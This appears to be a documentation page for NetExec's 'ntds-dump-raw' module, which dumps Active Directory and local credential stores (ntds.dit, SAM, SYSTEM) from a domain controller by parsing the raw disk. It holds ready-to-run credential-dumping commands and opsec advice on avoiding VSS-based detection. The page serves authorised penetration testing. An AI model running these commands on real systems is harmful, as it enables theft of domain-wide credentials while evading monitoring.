# `ntds-dump-raw`

> Extracting the ntds.dit, SAM, and SYSTEM files from DC by accessing the raw hard drive.

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-credential-access">Cred access</span> <span class="nxc-badge nb-cat">Credential Dumping</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">wmi</span> <span class="nxc-badge nb-proto">winrm</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-key-variant: Credential access / looting |
| **Protocols** | `smb`, `wmi`, `winrm` |
| **Requires** | `admin-cred-dc` |
| **Produces** | <span class="nxc-badge nb-prod-hot">ntds</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **admin specifically on a DC**.

!!! tip "When to use it"

    Use when vss/drsuapi NTDS dumping is blocked or monitored.

!!! danger "Opsec — loud"

    Reads the raw disk (NTFS parsing) to pull ntds.dit/SAM/SYSTEM without VSS; avoids some VSS-based detections but reads raw $MFT/partition structures, which some EDR flags.

??? note "Module options (`-o KEY=value`)"

    ```text
    TARGET: Specify the source from which the hashes will be extracted [NTDS, SAM, LSA] or any combination of them
    Usage: nxc smb $IP -u Username -p Password -M ntds-dump-raw -o TARGET=SAM
           nxc smb $IP -u Username -p Password -M ntds-dump-raw -o TARGET=NTDS,LSA,SAM
    $IP can be a Domain Controller or a regular Windows machine.
    ```

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M ntds-dump-raw
    ```

=== "wmi"

    ```bash
    nxc wmi <target> -u <user> -p <pass> -M ntds-dump-raw
    ```

=== "winrm"

    ```bash
    nxc winrm <target> -u <user> -p <pass> -M ntds-dump-raw
    ```

## See also

[`smb` protocol](../protocols/smb.md) · [`wmi` protocol](../protocols/wmi.md) · [`winrm` protocol](../protocols/winrm.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/ntds-dump-raw.py` (601 lines)</small>
